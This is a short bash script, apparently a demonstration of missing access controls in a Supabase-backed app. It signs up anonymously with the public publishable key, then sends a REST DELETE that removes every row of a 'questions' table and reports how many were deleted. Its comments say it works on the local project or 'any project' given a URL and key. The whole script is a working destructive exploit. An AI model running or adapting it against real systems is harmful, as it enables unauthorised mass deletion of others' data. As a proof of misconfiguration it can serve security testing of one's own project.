#!/usr/bin/env bash
# What anyone can do with the public key that ships in every browser.
#   scripts/hack.sh                      -> local project (.env.local)
#   scripts/hack.sh <url> <publishable>  -> any project
set -euo pipefail
[[ -f .env.local ]] && source .env.local
URL="${1:-$NEXT_PUBLIC_SUPABASE_URL}"
KEY="${2:-$NEXT_PUBLIC_SUPABASE_PUBLISHABLE_KEY}"

echo "1. Sign in anonymously, like any visitor of the app..."
TOKEN=$(curl -s -X POST "$URL/auth/v1/signup" \
  -H "apikey: $KEY" -H "Content-Type: application/json" -d '{}' \
  | sed -E 's/.*"access_token":"([^"]+)".*/\1/')

echo "2. Try to delete EVERY question of EVERY session..."
DELETED=$(curl -s -X DELETE "$URL/rest/v1/questions?id=gt.0" \
  -H "apikey: $KEY" -H "Authorization: Bearer $TOKEN" -H "Prefer: return=representation" \
  | { grep -o '"id":' || true; } | wc -l | tr -d ' ')

echo ""
echo "   => ${DELETED} questions deleted."
